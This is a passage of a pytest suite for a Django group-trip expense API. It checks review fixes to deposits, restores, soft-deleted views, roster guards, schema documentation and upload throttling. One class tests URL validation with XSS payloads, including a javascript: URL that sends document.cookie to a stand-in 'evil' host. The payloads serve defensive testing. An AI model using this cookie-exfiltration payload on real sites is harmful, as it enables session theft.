"""Code-review fixes, backend/expenses zone — the executable spec for findings 3-7, 34-36, 38.

Each class below pins ONE defect the 2026-08-22 review confirmed by running it. They are written
against the HTTP surface (the contract three surfaces read) rather than against the services, so
the assertions say what a bot or a phone would actually receive.

The trip is the fixture six of ``test_bookings_api`` in miniature: enough payer nodes to make a
roll-up visible, no more.

ALL assertions are UNMARKED (sqlite-fast) — correctness + authorization checks, which CLAUDE.md
forbids gating behind the postgres marker.
"""

import datetime
from decimal import Decimal

import pytest
from apps.expenses.models import Booking, Expense, ReceiptPhoto
from apps.trips.models import Category, Person
from django.core.files.storage import InMemoryStorage

from tests.backend.factories import (
    CategoryFactory,
    MembershipFactory,
    PersonFactory,
    TripFactory,
    make_upload,
)

pytestmark = pytest.mark.django_db

TODAY = datetime.date(2026, 8, 21)
DUE = datetime.date(2026, 8, 25)


# --------------------------------------------------------------------------- #
# Fixtures — a trip, three payer nodes, and the two Ф6 category kinds.
# --------------------------------------------------------------------------- #
@pytest.fixture
def trip(user):
    t = TripFactory(created_by=user)
    MembershipFactory(user=user, trip=t)
    return t


@pytest.fixture
def people(trip):
    zhenya = PersonFactory(trip=trip, display_name="Женя")
    tolya = PersonFactory(trip=trip, display_name="Толя")
    timofey = PersonFactory(trip=trip, display_name="Тимофей")
    return {"zhenya": zhenya, "tolya": tolya, "timofey": timofey}


@pytest.fixture
def excursion(trip):
    return CategoryFactory(trip=trip, name="Экскурсия", kind=Category.KIND_BOOKING)


@pytest.fixture
def housing(trip):
    return CategoryFactory(trip=trip, name="Жильё", kind=Category.KIND_STAY)


@pytest.fixture
def plain(trip):
    return CategoryFactory(trip=trip, name="Магазин", kind=Category.KIND_PLAIN)


def _shares(people):
    return [{"person": p.id, "ate": True, "drank": False} for p in people.values()]


def book_catamaran(client, trip, people, category, *, paid="60.00", price="240.00"):
    """The Э1 booking: a €240 catamaran held with a €60 deposit fronted by Женя."""
    return client.post(
        "/api/expenses/",
        {
            "trip": trip.id,
            "category": category.id,
            "title": "Катамаран",
            "date": str(TODAY),
            "total": paid,
            "participations": _shares(people),
            "alcohol": [],
            "payments": [{"payer": people["zhenya"].id, "amount": paid}],
            "booking": {"full_price": price, "due_date": str(DUE)},
        },
        format="json",
    )


def villa_payload(trip, people, housing, **booking_overrides):
    """A €720 villa, €216 paid, with a €200 refundable deposit held by Толя."""
    booking = {
        "full_price": "720.00",
        "due_date": "2026-08-20",
        "check_in": "2026-08-20",
        "check_out": "2026-08-26",
        "address": "Chania, Theotokopoulou 43",
        "listing_url": "booking.com/villa-chania-old-town",
        "deposit_amount": "200.00",
        "deposit_holder": people["tolya"].id,
    }
    booking.update(booking_overrides)
    return {
        "trip": trip.id,
        "category": housing.id,
        "title": "Вилла в Ханье",
        "date": str(TODAY),
        "total": "216.00",
        "participations": _shares(people),
        "alcohol": [],
        "payments": [{"payer": people["tolya"].id, "amount": "216.00"}],
        "booking": booking,
    }


# =========================================================================== #
# Finding 3 — editing an expense whose deposit is already returned.
# =========================================================================== #
class TestEditWithReturnedDeposit:
    """``_apply_booking`` assigned the deposit pair unconditionally and never touched the RETURN
    pair, so an edit that dropped the deposit left ``returned_at`` pointing at a NULL amount —
    straight into ``ck_booking_return_needs_deposit`` (a 500 and the whole edit lost), and an edit
    of a NOT-yet-returned deposit erased €200 and the person holding it without a word."""

    def _create_and_return(self, client, trip, people, housing):
        created = client.post(
            "/api/expenses/", villa_payload(trip, people, housing), format="json"
        )
        assert created.status_code == 201, created.json()
        expense_id = created.json()["expense"]["id"]
        returned = client.post(
            f"/api/expenses/{expense_id}/booking/deposit-return/", {}, format="json"
        )
        assert returned.status_code == 200, returned.json()
        return expense_id

    def test_dropping_a_returned_deposit_is_a_clean_409_not_a_500(
        self, authenticated_client, trip, people, housing
    ):
        """The one that used to be an unhandled IntegrityError."""
        expense_id = self._create_and_return(authenticated_client, trip, people, housing)

        payload = villa_payload(trip, people, housing)
        payload["booking"].pop("deposit_amount")
        payload["booking"].pop("deposit_holder")
        payload["reason"] = "убрал залог"
        resp = authenticated_client.put(
            f"/api/expenses/{expense_id}/", payload, format="json"
        )

        assert resp.status_code == 409, resp.content
        assert resp.json()["code"] == "DEPOSIT_ALREADY_RETURNED"
        # ...and the returned deposit is still on the row, intact.
        booking = Booking.objects.get(expense_id=expense_id)
        assert booking.deposit_amount == Decimal("200.00")
        assert booking.deposit_holder_id == people["tolya"].id
        assert booking.deposit_returned_at is not None

    def test_moving_a_returned_deposit_to_another_holder_is_refused(
        self, authenticated_client, trip, people, housing
    ):
        expense_id = self._create_and_return(authenticated_client, trip, people, housing)

        payload = villa_payload(trip, people, housing)
        payload["booking"]["deposit_holder"] = people["timofey"].id
        payload["reason"] = "переписал держателя"
        resp = authenticated_client.put(
            f"/api/expenses/{expense_id}/", payload, format="json"
        )

        assert resp.status_code == 409, resp.content
        assert resp.json()["code"] == "DEPOSIT_ALREADY_RETURNED"
        assert Booking.objects.get(expense_id=expense_id).deposit_holder_id == people["tolya"].id

    def test_an_ordinary_edit_of_a_returned_booking_still_works(
        self, authenticated_client, trip, people, housing
    ):
        """The guard must not brick the row: re-sending the SAME deposit is a legal edit."""
        expense_id = self._create_and_return(authenticated_client, trip, people, housing)

        payload = villa_payload(trip, people, housing)
        payload["title"] = "Вилла в Ханье (исправлено)"
        payload["reason"] = "поправил название"
        resp = authenticated_client.put(
            f"/api/expenses/{expense_id}/", payload, format="json"
        )

        assert resp.status_code == 200, resp.content
        assert resp.json()["expense"]["title"] == "Вилла в Ханье (исправлено)"
        assert resp.json()["booking"]["deposit"]["returned_at"] is not None

    def test_dropping_a_deposit_that_was_never_returned_is_still_allowed(
        self, authenticated_client, trip, people, housing
    ):
        """The correction path stays open — and the return pair stays coherent afterwards."""
        created = authenticated_client.post(
            "/api/expenses/", villa_payload(trip, people, housing), format="json"
        )
        expense_id = created.json()["expense"]["id"]

        payload = villa_payload(trip, people, housing)
        payload["booking"].pop("deposit_amount")
        payload["booking"].pop("deposit_holder")
        payload["reason"] = "залог внесён по ошибке"
        resp = authenticated_client.put(
            f"/api/expenses/{expense_id}/", payload, format="json"
        )

        assert resp.status_code == 200, resp.content
        booking = Booking.objects.get(expense_id=expense_id)
        assert booking.deposit_amount is None
        assert booking.deposit_holder_id is None
        assert booking.deposit_returned_at is None
        assert booking.deposit_returned_by_id is None


# =========================================================================== #
# Findings 4 + 35 — restoring an expense whose booking was cancelled «вернули».
# =========================================================================== #
class TestRestoreAfterRefundedCancel:
    """A refunded cancellation IS the soft-delete (that is how the money leaves the balances), so
    the restore that puts the money back must be the un-cancel. It was not: the booking stayed
    ``cancelled/refunded`` while every share came back, and the card asserted both at once."""

    def _cancel_refunded(self, client, trip, people, excursion):
        created = book_catamaran(client, trip, people, excursion)
        assert created.status_code == 201, created.json()
        expense_id = created.json()["expense"]["id"]
        cancelled = client.post(
            f"/api/expenses/{expense_id}/booking/cancel/",
            {"outcome": "refunded", "reason": "шторм"},
            format="json",
        )
        assert cancelled.status_code == 200, cancelled.json()
        assert cancelled.json()["balances"]["edges"] == []
        return expense_id

    def test_restore_reopens_the_booking_instead_of_contradicting_the_balances(
        self, authenticated_client, trip, people, excursion
    ):
        expense_id = self._cancel_refunded(
            authenticated_client, trip, people, excursion
        )

        restored = authenticated_client.post(
            f"/api/expenses/{expense_id}/restore/",
            {"reason": "отменили по ошибке"},
            format="json",
        )
        assert restored.status_code == 200, restored.content

        booking = Booking.objects.get(expense_id=expense_id)
        assert booking.status == Booking.STATUS_BOOKED
        assert booking.cancel_outcome == ""

        # The card and the balances now say the same thing: the money is owed again BECAUSE the
        # booking is live again.
        detail = authenticated_client.get(f"/api/expenses/{expense_id}/")
        assert detail.status_code == 200, detail.content
        body = detail.json()
        assert body["booking"]["status"] == "booked"
        assert body["booking"]["cancel_outcome"] is None
        assert body["balances"]["edges"], "the restored deposit must be back in the balances"

    def test_the_reopened_booking_can_be_acted_on_again(
        self, authenticated_client, trip, people, excursion
    ):
        """The dead end: settle and cancel both answered 409 BOOKING_CLOSED forever after."""
        expense_id = self._cancel_refunded(
            authenticated_client, trip, people, excursion
        )
        authenticated_client.post(
            f"/api/expenses/{expense_id}/restore/",
            {"reason": "отменили по ошибке"},
            format="json",
        )

        settled = authenticated_client.post(
            f"/api/expenses/{expense_id}/booking/settle/",
            {"amount": "180.00", "payer": people["zhenya"].id},
            format="json",
        )
        assert settled.status_code == 200, settled.content
        assert settled.json()["booking"]["status"] == "paid"

    def test_a_burned_cancellation_is_NOT_undone_by_a_restore(
        self, authenticated_client, trip, people, excursion
    ):
        """«Сгорела» leaves the expense ACTIVE, so its cancellation is not what a delete undid.
        A delete-then-restore of a burned booking must leave the burn exactly where it was."""
        created = book_catamaran(authenticated_client, trip, people, excursion)
        expense_id = created.json()["expense"]["id"]
        authenticated_client.post(
            f"/api/expenses/{expense_id}/booking/cancel/",
            {"outcome": "burned", "reason": "не поехали"},
            format="json",
        )
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "убрал из ленты"}, format="json"
        )
        authenticated_client.post(
            f"/api/expenses/{expense_id}/restore/",
            {"reason": "вернул"},
            format="json",
        )

        booking = Booking.objects.get(expense_id=expense_id)
        assert booking.status == Booking.STATUS_CANCELLED
        assert booking.cancel_outcome == Booking.OUTCOME_BURNED

    def test_restoring_an_ordinary_expense_is_untouched(
        self, authenticated_client, trip, people, plain
    ):
        created = authenticated_client.post(
            "/api/expenses/",
            {
                "trip": trip.id,
                "category": plain.id,
                "title": "Магазин",
                "date": str(TODAY),
                "total": "30.00",
                "participations": _shares(people),
                "alcohol": [],
                "payments": [{"payer": people["zhenya"].id, "amount": "30.00"}],
            },
            format="json",
        )
        expense_id = created.json()["expense"]["id"]
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "не туда"}, format="json"
        )
        resp = authenticated_client.post(
            f"/api/expenses/{expense_id}/restore/", {"reason": "вернул"}, format="json"
        )
        assert resp.status_code == 200, resp.content
        assert Expense.all_objects.get(pk=expense_id).status == Expense.Status.ACTIVE


# =========================================================================== #
# Findings 6 + 7 — the detail GET of a soft-deleted expense.
# =========================================================================== #
class TestDisabledExpenseDetail:
    """``retrieve`` resolved through the ACTIVE-only manager, so the card of an expense the user
    had just deleted (or just cancelled «вернули») answered 404 — and the whole «Расход скрыт /
    Восстановить» branch it was written for could never render."""

    def _create(self, client, trip, people, plain):
        created = client.post(
            "/api/expenses/",
            {
                "trip": trip.id,
                "category": plain.id,
                "title": "Таверна",
                "date": str(TODAY),
                "total": "30.00",
                "participations": _shares(people),
                "alcohol": [],
                "payments": [{"payer": people["zhenya"].id, "amount": "30.00"}],
            },
            format="json",
        )
        assert created.status_code == 201, created.json()
        return created.json()["expense"]["id"]

    def test_the_card_of_a_soft_deleted_expense_still_loads(
        self, authenticated_client, trip, people, plain
    ):
        expense_id = self._create(authenticated_client, trip, people, plain)
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "внесено по ошибке"}, format="json"
        )

        resp = authenticated_client.get(f"/api/expenses/{expense_id}/")
        assert resp.status_code == 200, resp.content
        assert resp.json()["expense"]["status"] == "disabled"
        # It contributes nothing to the money — that is what the soft delete means.
        assert resp.json()["balances"]["edges"] == []

    def test_the_card_after_a_refunded_cancellation_still_loads(
        self, authenticated_client, trip, people, excursion
    ):
        created = book_catamaran(authenticated_client, trip, people, excursion)
        expense_id = created.json()["expense"]["id"]
        authenticated_client.post(
            f"/api/expenses/{expense_id}/booking/cancel/",
            {"outcome": "refunded", "reason": "шторм"},
            format="json",
        )

        resp = authenticated_client.get(f"/api/expenses/{expense_id}/")
        assert resp.status_code == 200, resp.content
        assert resp.json()["expense"]["status"] == "disabled"
        assert resp.json()["booking"]["cancel_outcome"] == "refunded"

    def test_a_non_member_still_gets_404_on_a_disabled_expense(
        self, api_client, authenticated_client, trip, people, plain
    ):
        """The manager switch must not widen visibility one inch (the IDOR spine)."""
        from tests.backend.factories import UserFactory

        expense_id = self._create(authenticated_client, trip, people, plain)
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "внесено по ошибке"}, format="json"
        )

        api_client.force_authenticate(user=UserFactory())
        assert api_client.get(f"/api/expenses/{expense_id}/").status_code == 404

    def test_a_row_UNDONE_from_the_write_toast_stays_out_of_the_detail(
        self, authenticated_client, trip, people, plain
    ):
        """The D3 boundary. Opening the card to tombstones must not hand «Отменить» back the
        visibility it exists to remove — an undone row left every client surface on purpose."""
        expense_id = self._create(authenticated_client, trip, people, plain)
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/",
            {"reason": "отменено сразу после записи", "hide_from_feed": True},
            format="json",
        )

        assert authenticated_client.get(f"/api/expenses/{expense_id}/").status_code == 404
        # ...and the author's own escape hatch now leads somewhere, instead of listing a row
        # whose card 404s.
        opened = authenticated_client.get(
            f"/api/expenses/{expense_id}/?include_hidden=1"
        )
        assert opened.status_code == 200, opened.content
        assert opened.json()["expense"]["status"] == "disabled"

    def test_editing_a_soft_deleted_expense_is_still_refused(
        self, authenticated_client, trip, people, plain
    ):
        """Only READ was opened. A write against a tombstone stays a 404."""
        expense_id = self._create(authenticated_client, trip, people, plain)
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "внесено по ошибке"}, format="json"
        )
        resp = authenticated_client.put(
            f"/api/expenses/{expense_id}/",
            {
                "trip": trip.id,
                "category": plain.id,
                "title": "Таверна",
                "date": str(TODAY),
                "total": "30.00",
                "participations": _shares(people),
                "alcohol": [],
                "payments": [{"payer": people["zhenya"].id, "amount": "30.00"}],
                "reason": "правка",
            },
            format="json",
        )
        assert resp.status_code == 404


# =========================================================================== #
# Finding 5 — the roster guard counted children of soft-deleted expenses.
# =========================================================================== #
class TestPersonGuardCountsActiveExpensesOnly:
    """``assert_person_not_in_ledger`` promised "ACTIVE only, deliberately" and filtered by the
    status of the CHILD ROW instead — which ``disable_expense`` never touches. So one mistaken
    expense, corrected by deleting it, pinned its participants in the roster for good."""

    def _one_expense(self, client, trip, people, plain, participants):
        return client.post(
            "/api/expenses/",
            {
                "trip": trip.id,
                "category": plain.id,
                "title": "Магазин",
                "date": str(TODAY),
                "total": "30.00",
                "participations": [
                    {"person": p.id, "ate": True, "drank": False} for p in participants
                ],
                "alcohol": [],
                "payments": [{"payer": participants[0].id, "amount": "30.00"}],
            },
            format="json",
        )

    def test_a_participant_of_a_deleted_expense_can_be_pruned(
        self, authenticated_client, trip, people, plain
    ):
        olya = PersonFactory(trip=trip, display_name="Оля")
        created = self._one_expense(
            authenticated_client, trip, people, plain, [people["zhenya"], olya]
        )
        expense_id = created.json()["expense"]["id"]
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "внесли по ошибке"}, format="json"
        )

        resp = authenticated_client.delete(
            f"/api/persons/{olya.id}/", {"reason": "добавили по ошибке"}, format="json"
        )
        assert resp.status_code == 204, resp.content
        assert Person.all_objects.get(pk=olya.id).status == Person.Status.DISABLED

    def test_a_payer_of_a_deleted_expense_can_be_pruned(
        self, authenticated_client, trip, people, plain
    ):
        olya = PersonFactory(trip=trip, display_name="Оля")
        created = self._one_expense(authenticated_client, trip, people, plain, [olya])
        expense_id = created.json()["expense"]["id"]
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "внесли по ошибке"}, format="json"
        )

        resp = authenticated_client.delete(
            f"/api/persons/{olya.id}/", {"reason": "добавили по ошибке"}, format="json"
        )
        assert resp.status_code == 204, resp.content

    def test_a_participant_of_a_LIVE_expense_is_still_held(
        self, authenticated_client, trip, people, plain
    ):
        """The guard must keep doing its job — this is the half that was already right."""
        olya = PersonFactory(trip=trip, display_name="Оля")
        self._one_expense(
            authenticated_client, trip, people, plain, [people["zhenya"], olya]
        )
        resp = authenticated_client.delete(
            f"/api/persons/{olya.id}/", {"reason": "добавили по ошибке"}, format="json"
        )
        assert resp.status_code == 400, resp.content
        assert resp.json()["code"] == "PERSON_IN_LEDGER"


# =========================================================================== #
# Finding 36 — the deposit holder was invisible to the same guard.
# =========================================================================== #
class TestDepositHolderHeldByTheGuard:
    """A deposit is real money one named person is owed, and it lives in NO participation, NO
    payment and NO settlement. Removing that person left the villa card pointing at an id the
    roster no longer resolves — silently, because the card drops the suffix when the lookup fails."""

    def test_an_open_deposit_holds_its_holder_in_the_roster(
        self, authenticated_client, trip, people, housing
    ):
        holder = PersonFactory(trip=trip, display_name="Тимофей-казначей")
        payload = villa_payload(trip, people, housing)
        payload["booking"]["deposit_holder"] = holder.id
        created = authenticated_client.post("/api/expenses/", payload, format="json")
        assert created.status_code == 201, created.json()

        resp = authenticated_client.delete(
            f"/api/persons/{holder.id}/", {"reason": "уехал"}, format="json"
        )
        assert resp.status_code == 400, resp.content
        assert resp.json()["code"] == "PERSON_IN_LEDGER"

    def test_a_RETURNED_deposit_STILL_holds_its_holder(
        self, authenticated_client, trip, people, housing
    ):
        """REVERSED by round 2, deliberately — this test used to assert 204.

        «The money is back in his pocket and the ledger is done with the name» was wrong: the
        returned pair is FROZEN on the booking row, so it names him for as long as the expense
        lives, and once he left the roster the villa could never be saved again — an edit that
        carries the holder is a 400 (the write serializer validates against the ACTIVE roster) and
        an edit that drops the deposit or the booking is a 409 (the freeze). Releasing him bought
        a prunable roster at the price of the trip's largest expense becoming read-only forever.

        The roster stays fixable through the door the sibling branches already use: delete the
        expense, prune, and the restore brings the name back (``_revive_named_persons``) — see the
        test below and ``test_expenses_review2_fixes.py``.
        """
        holder = PersonFactory(trip=trip, display_name="Тимофей-казначей")
        payload = villa_payload(trip, people, housing)
        payload["booking"]["deposit_holder"] = holder.id
        expense_id = authenticated_client.post(
            "/api/expenses/", payload, format="json"
        ).json()["expense"]["id"]
        authenticated_client.post(
            f"/api/expenses/{expense_id}/booking/deposit-return/", {}, format="json"
        )

        resp = authenticated_client.delete(
            f"/api/persons/{holder.id}/", {"reason": "уехал"}, format="json"
        )
        assert resp.status_code == 400, resp.content
        assert resp.json()["code"] == "PERSON_IN_LEDGER"

    def test_a_deposit_on_a_DELETED_expense_releases_its_holder(
        self, authenticated_client, trip, people, housing
    ):
        """Symmetric with finding 5: a tombstoned expense owes nobody anything."""
        holder = PersonFactory(trip=trip, display_name="Тимофей-казначей")
        payload = villa_payload(trip, people, housing)
        payload["booking"]["deposit_holder"] = holder.id
        expense_id = authenticated_client.post(
            "/api/expenses/", payload, format="json"
        ).json()["expense"]["id"]
        authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "внесли по ошибке"}, format="json"
        )

        resp = authenticated_client.delete(
            f"/api/persons/{holder.id}/", {"reason": "уехал"}, format="json"
        )
        assert resp.status_code == 204, resp.content


# =========================================================================== #
# Finding 34 — the listing_url scheme probe and the C0 controls.
# =========================================================================== #
class TestListingUrlSchemeProbe:
    """The probe dropped only PYTHON whitespace. A browser's HTML parser also drops leading C0
    controls before it resolves an href, so ``"\\x01javascript:…"`` was a live javascript: URL the
    server had waved through — while the byte-identical ``"\\tjavascript:…"`` was a 400."""

    @pytest.mark.parametrize(
        "prefix",
        ["\x01", "\x08", "\x0e", "\x1b", "\t", " ", "\x0c", "\x1f"],
        ids=["soh", "bs", "so", "esc", "tab", "space", "ff", "us"],
    )
    def test_a_control_prefixed_javascript_url_is_refused(
        self, authenticated_client, trip, people, housing, prefix
    ):
        payload = villa_payload(
            trip,
            people,
            housing,
            listing_url=f"{prefix}javascript:fetch('https://evil/'+document.cookie)",
        )
        resp = authenticated_client.post("/api/expenses/", payload, format="json")
        assert resp.status_code == 400, resp.content

    def test_a_control_spliced_into_the_scheme_is_refused(
        self, authenticated_client, trip, people, housing
    ):
        payload = villa_payload(
            trip, people, housing, listing_url="java\x01script:alert(1)"
        )
        resp = authenticated_client.post("/api/expenses/", payload, format="json")
        assert resp.status_code == 400, resp.content

    def test_the_scheme_less_link_people_actually_paste_still_works(
        self, authenticated_client, trip, people, housing
    ):
        payload = villa_payload(
            trip, people, housing, listing_url="booking.com/villa-chania-old-town"
        )
        resp = authenticated_client.post("/api/expenses/", payload, format="json")
        assert resp.status_code == 201, resp.content
        assert (
            resp.json()["booking"]["listing_url"] == "booking.com/villa-chania-old-town"
        )

    def test_a_real_https_link_still_works(
        self, authenticated_client, trip, people, housing
    ):
        payload = villa_payload(
            trip, people, housing, listing_url="https://airbnb.com/rooms/12345"
        )
        resp = authenticated_client.post("/api/expenses/", payload, format="json")
        assert resp.status_code == 201, resp.content


# =========================================================================== #
# Finding 2 — the OpenAPI schema lied about the expense contract.
# =========================================================================== #
class TestExpenseSchemaTellsTheTruth:
    """CLAUDE.md calls the generated OpenAPI document «the contract three surfaces read», and the
    bot and the iOS client are supposed to be BUILT from it. It typed ``payers`` and ``booking`` as
    ``string`` (both required, ``booking`` not nullable — so a strict client rejects every history
    page, where ``booking`` is genuinely ``null`` on an ordinary bill), and it documented all five
    Ф6 booking/message actions as taking and returning ``ExpenseRead`` in both directions, because
    an ``@action`` with no ``serializer_class`` inherits the viewset's."""

    @pytest.fixture(scope="class")
    def schema(self):
        from drf_spectacular.generators import SchemaGenerator

        return SchemaGenerator().get_schema(request=None, public=True)

    def test_payers_is_an_array_of_person_ids(self, schema):
        payers = schema["components"]["schemas"]["ExpenseRead"]["properties"]["payers"]
        assert payers["type"] == "array", payers
        assert payers["items"]["type"] == "integer", payers

    def test_booking_is_a_nullable_object_not_a_string(self, schema):
        booking = schema["components"]["schemas"]["ExpenseRead"]["properties"]["booking"]
        assert booking.get("nullable") is True, booking
        # Either inline or behind a $ref/allOf — what matters is that it is not `type: string`.
        assert booking.get("type") != "string", booking

    @pytest.mark.parametrize(
        "path,component",
        [
            ("/api/expenses/{id}/booking/settle/", "BookingSettle"),
            ("/api/expenses/{id}/booking/cancel/", "BookingCancel"),
            ("/api/expenses/{id}/messages/pin/", "MessagePin"),
        ],
    )
    def test_the_booking_actions_document_their_OWN_request_body(
        self, schema, path, component
    ):
        body = schema["paths"][path]["post"]["requestBody"]["content"][
            "application/json"
        ]["schema"]
        assert component in body["$ref"], body

    def test_the_deposit_return_action_takes_no_body(self, schema):
        """It is a one-tap fact; documenting an ExpenseRead body invited clients to send one."""
        assert (
            "requestBody"
            not in schema["paths"]["/api/expenses/{id}/booking/deposit-return/"]["post"]
        )

    def test_the_thread_is_documented_as_messages_not_as_expenses(self, schema):
        assert "ExpenseMessage" in schema["components"]["schemas"]
        thread = schema["paths"]["/api/expenses/{id}/messages/"]["get"]["responses"][
            "200"
        ]["content"]["application/json"]["schema"]
        assert thread["type"] == "array", thread
        assert "ExpenseMessage" in thread["items"]["$ref"], thread

    def test_the_whole_schema_generates_without_a_warning_or_an_error(self):
        """The gate. Every line it collects is a lie in the document, and nothing else catches one.

        NO LONGER SCOPED TO THIS APP. It used to filter down to ``apps/expenses`` because
        ``apps/shopping`` and ``apps/trips`` still carried the same class of gap and were owned
        elsewhere, so a global assertion here would have failed on their account and been muted —
        which is how the count reached 42 in the first place. Ф7 cleaned both (see
        tests/backend/test_schema_shopping_trips.py) and the generator now emits NOTHING for the
        whole surface, so the gate guards the whole surface: an unannotated method field or an
        unguessable ``APIView`` added ANYWHERE in the API turns this red, in whichever app it
        lands. The per-app gates next door stay only for a failure message that names the app.
        """
        from drf_spectacular.drainage import GENERATOR_STATS
        from drf_spectacular.generators import SchemaGenerator

        GENERATOR_STATS.reset()
        with GENERATOR_STATS.silence():
            SchemaGenerator().get_schema(request=None, public=True)
        complaints = sorted(
            list(GENERATOR_STATS._warn_cache) + list(GENERATOR_STATS._error_cache)
        )
        GENERATOR_STATS.reset()
        assert complaints == [], "\n".join(complaints)


# =========================================================================== #
# Finding 38 — the receipt upload was the only expensive authenticated path with no throttle.
# =========================================================================== #
class TestReceiptUploadIsThrottled:
    """The avatar upload is throttled at 12/min because it is expensive; the receipt upload allows
    10 MB and 40 Mpx against the avatar's 5 MB and 24 Mpx, and had no scope at all. 30 uploads in
    a row all returned 201."""

    @pytest.fixture(autouse=True)
    def _isolated_receipt_storage(self, monkeypatch):
        """Point ``ReceiptPhoto.file`` at a fresh in-memory store — the FIELD, not ``STORAGES``."""
        field = ReceiptPhoto._meta.get_field("file")
        monkeypatch.setattr(field, "storage", InMemoryStorage())
        yield

    def test_a_burst_of_receipt_uploads_is_cut_off(
        self, authenticated_client, trip, people, plain
    ):
        created = authenticated_client.post(
            "/api/expenses/",
            {
                "trip": trip.id,
                "category": plain.id,
                "title": "Таверна",
                "date": str(TODAY),
                "total": "30.00",
                "participations": _shares(people),
                "alcohol": [],
                "payments": [{"payer": people["zhenya"].id, "amount": "30.00"}],
            },
            format="json",
        )
        expense_id = created.json()["expense"]["id"]

        codes = [
            authenticated_client.post(
                f"/api/expenses/{expense_id}/receipts/",
                {"file": make_upload()},
                format="multipart",
            ).status_code
            for _ in range(20)
        ]
        assert 429 in codes, f"the receipt upload is unthrottled: {codes}"
        # The cut-off is a rate, not a wall: the first uploads must succeed.
        assert codes[0] == 201, codes


# =========================================================================== #
# Round-2 finding 7 — the composite expense routes were documented as ``ExpenseRead``
# in BOTH directions, and finding 13 — the audited DELETE body was documented nowhere.
# =========================================================================== #
def _deref(schema, node):
    """Follow ``$ref`` / a single-branch ``allOf`` until a real object is in hand."""
    hops = 0
    while isinstance(node, dict) and ("$ref" in node or "allOf" in node):
        hops += 1
        assert hops < 10, f"cyclic $ref while resolving {node}"
        if "$ref" in node:
            node = schema["components"]["schemas"][node["$ref"].rsplit("/", 1)[-1]]
        else:
            (node,) = node["allOf"]
    return node


def _request_properties(schema, path, method):
    """The property NAMES the document promises for one operation's REQUEST body."""
    body = schema["paths"][path][method]["requestBody"]
    node = _deref(schema, body["content"]["application/json"]["schema"])
    return set(node["properties"])


def _response_properties(schema, path, method, status):
    """The property NAMES the document promises for one operation's RESPONSE body."""
    body = schema["paths"][path][method]["responses"][str(status)]
    node = _deref(schema, body["content"]["application/json"]["schema"])
    if node.get("type") == "array":
        node = _deref(schema, node["items"])
    return set(node["properties"])


def _assert_response_matches(schema, path, method, resp):
    """The live body carries EXACTLY the documented keys, and its status is documented."""
    documented_statuses = set(schema["paths"][path][method]["responses"])
    assert str(resp.status_code) in documented_statuses, (
        f"{method.upper()} {path} answered {resp.status_code}, "
        f"documented: {sorted(documented_statuses)}"
    )
    documented = _response_properties(schema, path, method, resp.status_code)
    assert set(resp.json()) == documented, (
        f"{method.upper()} {path} {resp.status_code}: live keys "
        f"{sorted(set(resp.json()))} != documented {sorted(documented)}"
    )


def _assert_conforms(schema, node, value, where="body"):
    """Compare a live value against a documented node, RECURSIVELY, key for key.

    ``_assert_response_matches`` only reaches the top level, and the top level is not where the
    money is: ``breakdown.per_payer_balance[…].amount`` and ``booking.deposit.returned_at`` are.
    Nullability is checked on the RAW node (a ``$ref`` behind ``allOf`` carries ``nullable`` on the
    wrapper, which dereferencing would throw away).
    """
    if value is None:
        assert node.get("nullable") is True, f"{where}: live null, documented non-nullable"
        return
    node = _deref(schema, node)
    if node.get("type") == "array":
        for i, row in enumerate(value):
            _assert_conforms(schema, node["items"], row, f"{where}[{i}]")
        return
    if "properties" not in node:
        return  # a scalar (or a deliberately free-form object) — nothing to compare
    assert isinstance(value, dict), f"{where}: documented as an object, live {type(value)}"
    assert set(value) == set(node["properties"]), (
        f"{where}: live keys {sorted(value)} != documented {sorted(node['properties'])}"
    )
    for key, item in value.items():
        _assert_conforms(schema, node["properties"][key], item, f"{where}.{key}")


class TestTheCompositeExpenseRoutesTellTheTruth:
    """``ExpenseViewSet.serializer_class = ExpenseReadSerializer`` and no ``@extend_schema`` on the
    CRUD methods, so the document said create/retrieve/update take AND return the flat history row.
    A client generated from it would POST ``{id, trip, payers, ...}`` — no ``participations``, no
    ``payments`` — and parse the answer as a flat row with no ``breakdown`` and no ``balances``.
    Round 1 fixed exactly this for the five ``@action`` routes and left the money path itself."""

    @pytest.fixture(scope="class")
    def schema(self):
        from drf_spectacular.generators import SchemaGenerator

        return SchemaGenerator().get_schema(request=None, public=True)

    @pytest.fixture
    def payload(self, trip, people, plain):
        return {
            "trip": trip.id,
            "category": plain.id,
            "title": "Таверна",
            "date": str(TODAY),
            "total": "30.00",
            "participations": _shares(people),
            "alcohol": [],
            "payments": [{"payer": people["zhenya"].id, "amount": "30.00"}],
        }

    # ---------------------------------------------------------------- write side
    def test_the_create_body_is_the_write_payload_not_the_read_row(self, schema):
        documented = _request_properties(schema, "/api/expenses/", "post")
        assert {"trip", "category", "date", "total", "participations", "payments"} <= documented
        assert not ({"id", "status", "payers", "created_by"} & documented), documented

    def test_the_edit_body_carries_the_composite_payload_and_the_audit_reason(self, schema):
        documented = _request_properties(schema, "/api/expenses/{id}/", "put")
        assert {"category", "date", "total", "participations", "payments", "reason"} <= documented
        assert not ({"id", "status", "payers"} & documented), documented

    # ----------------------------------------------------------------- read side
    def test_the_create_response_is_the_composite_detail(
        self, authenticated_client, schema, payload
    ):
        resp = authenticated_client.post("/api/expenses/", payload, format="json")
        assert resp.status_code == 201, resp.json()
        _assert_response_matches(schema, "/api/expenses/", "post", resp)

    def test_the_replay_of_a_create_is_a_documented_status(
        self, authenticated_client, schema, payload
    ):
        first = authenticated_client.post(
            "/api/expenses/", payload, format="json", HTTP_IDEMPOTENCY_KEY="k-1"
        )
        assert first.status_code == 201, first.json()
        replay = authenticated_client.post(
            "/api/expenses/", payload, format="json", HTTP_IDEMPOTENCY_KEY="k-1"
        )
        assert replay.status_code == 200, replay.json()
        _assert_response_matches(schema, "/api/expenses/", "post", replay)

    def test_the_detail_response_is_the_composite_detail(
        self, authenticated_client, schema, payload
    ):
        created = authenticated_client.post("/api/expenses/", payload, format="json")
        expense_id = created.json()["expense"]["id"]
